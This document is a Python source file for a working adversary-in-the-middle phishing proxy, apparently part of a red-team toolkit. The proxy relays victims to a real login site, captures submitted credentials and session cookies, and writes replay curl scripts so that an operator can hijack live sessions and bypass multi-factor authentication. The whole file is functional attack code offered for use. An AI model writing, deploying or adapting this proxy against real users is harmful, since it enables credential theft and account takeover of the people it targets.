#!/usr/bin/env python3
"""offensive-phishing - adversary-in-the-middle reverse proxy.

Real AiTM: victim talks to this proxy, the proxy talks to the real site. Login
POST bodies are captured before forwarding, and every Set-Cookie coming back is
stored per session - so the operator gets a live session, not just a password.
Works with plain HTTP or HTTPS (supply --cert/--key); cookie capture is what
beats MFA.

  python3 tools/muse-run.py phishing --listen 8443 --target https://login.example.tld \
      --cert cert.pem --key key.pem --out evidence
"""
import argparse
import gzip
import http.client
import json
import os
import ssl
import sys
import threading
import time
import urllib.parse
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), *([".."] * 4)))
sys.path.insert(0, os.path.join(ROOT, "tools", "lib"))
from mred import log

TARGET = ""
OUT = "."
SESSIONS = {}
LOCK = threading.Lock()
HOP = {"connection", "keep-alive", "proxy-authenticate", "proxy-authorization",
       "te", "trailers", "transfer-encoding", "upgrade", "content-length", "host"}


def capture(sid, kind, data):
    with LOCK:
        SESSIONS.setdefault(sid, {"cookies": {}, "creds": [], "first": time.time()})
        if kind == "cookie":
            SESSIONS[sid]["cookies"].update(data)
        else:
            SESSIONS[sid]["creds"].append(data)
        os.makedirs(OUT, exist_ok=True)
        with open(os.path.join(OUT, "sessions.json"), "w") as f:
            json.dump(SESSIONS, f, indent=2)
        cookie = "; ".join(f"{k}={v}" for k, v in SESSIONS[sid]["cookies"].items())
        with open(os.path.join(OUT, f"curl-{sid}.sh"), "w") as f:
            f.write(f"#!/bin/sh\ncurl -s '{TARGET.rstrip('/')}/' \\\n"
                    f"  -H 'Cookie: {cookie}' \\\n"
                    f"  -H 'User-Agent: Mozilla/5.0' \\\n  --compressed\n")
            os.chmod(os.path.join(OUT, f"curl-{sid}.sh"), 0o755)


class Proxy(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def log_message(self, fmt, *args):
        pass

    def _forward(self):
        parsed = urllib.parse.urlparse(TARGET)
        target_host = parsed.hostname
        target_port = parsed.port or (443 if parsed.scheme == "https" else 80)
        sid = self.headers.get("X-Mred-Sid") or self.client_address[0]

        length = int(self.headers.get("Content-Length", 0) or 0)
        body = self.rfile.read(length) if length else b""

        ctype = self.headers.get("Content-Type", "")
        if body and ("json" in ctype or "form" in ctype):
            try:
                shown = body.decode("utf-8", "ignore")[:1500]
            except Exception:
                shown = "<binary>"
            capture(sid, "cred", {"path": self.path, "ctype": ctype, "body": shown,
                                  "ua": self.headers.get("User-Agent", "")[:200]})
            log.ok(f"[CRED {sid}] {self.path} -> {shown[:160]}")

        headers = {k: v for k, v in self.headers.items() if k.lower() not in HOP}
        headers["Host"] = target_host

        conn = (http.client.HTTPSConnection(target_host, target_port, timeout=25,
                                            context=ssl._create_unverified_context())
                if parsed.scheme == "https"
                else http.client.HTTPConnection(target_host, target_port, timeout=25))
        path = parsed.path.rstrip("/") + self.path if parsed.path else self.path
        try:
            conn.request(self.command, path, body=body or None, headers=headers)
            resp = conn.getresponse()
            data = resp.read()
        except Exception as e:
            log.err(f"forward gagal: {e}")
            self.send_error(502)
            return

        new_cookies = {}
        for k, v in resp.getheaders():
            if k.lower() == "set-cookie":
                name = v.split("=", 1)[0]
                new_cookies[name] = v.split(";", 1)[0].split("=", 1)[1]
        if new_cookies:
            capture(sid, "cookie", new_cookies)
            log.ok(f"[COOKIE {sid}] {', '.join(new_cookies)}")

        self.send_response(resp.status)
        for k, v in resp.getheaders():
            lk = k.lower()
            if lk in HOP or lk == "content-encoding":
                continue
            if lk == "location":
                host_port = self.headers.get("Host", "localhost")
                v = v.replace(f"https://{target_host}", f"https://{host_port}")
                v = v.replace(f"http://{target_host}", f"https://{host_port}")
            self.send_header(k, v)
        if resp.getheader("Content-Encoding", "").lower() == "gzip":
            data = gzip.decompress(data) if data else data
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        if self.command != "HEAD":
            self.wfile.write(data)

    do_GET = do_POST = do_PUT = do_DELETE = do_PATCH = do_HEAD = _forward


def run(a):
    global TARGET, OUT
    TARGET, OUT = a.target, a.out or "."
    if not a.target.startswith("http"):
        log.err("--target wajib https://host")
        return 1
    os.makedirs(OUT, exist_ok=True)
    srv = ThreadingHTTPServer((a.bind, a.listen), Proxy)
    if a.cert and a.key:
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        ctx.load_cert_chain(a.cert, a.key)
        srv.socket = ctx.wrap_socket(srv.socket, server_side=True)
        scheme = "https"
    else:
        scheme = "http"
    log.banner("phishing AiTM")
    log.ok(f"proxy {scheme}://0.0.0.0:{a.listen} -> {TARGET}")
    log.info(f"capture: creds + cookie sesi -> {OUT}/sessions.json, {OUT}/curl-<ip>.sh")
    log.warn("cookie sesi adalah kunci; password saja tidak cukup untuk MFA")
    try:
        srv.serve_forever()
    except KeyboardInterrupt:
        log.warn("stop")
    return 0


def add_args(p):
    p.add_argument("--listen", type=int, default=8443)
    p.add_argument("--bind", default="0.0.0.0")
    p.add_argument("--target", required=True, help="https://login.target.tld")
    p.add_argument("--cert", default="")
    p.add_argument("--key", default="")
    p.add_argument("--out", default="evidence")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(prog="offensive_phishing", description=__doc__)
    add_args(ap)
    sys.exit(run(ap.parse_args()))
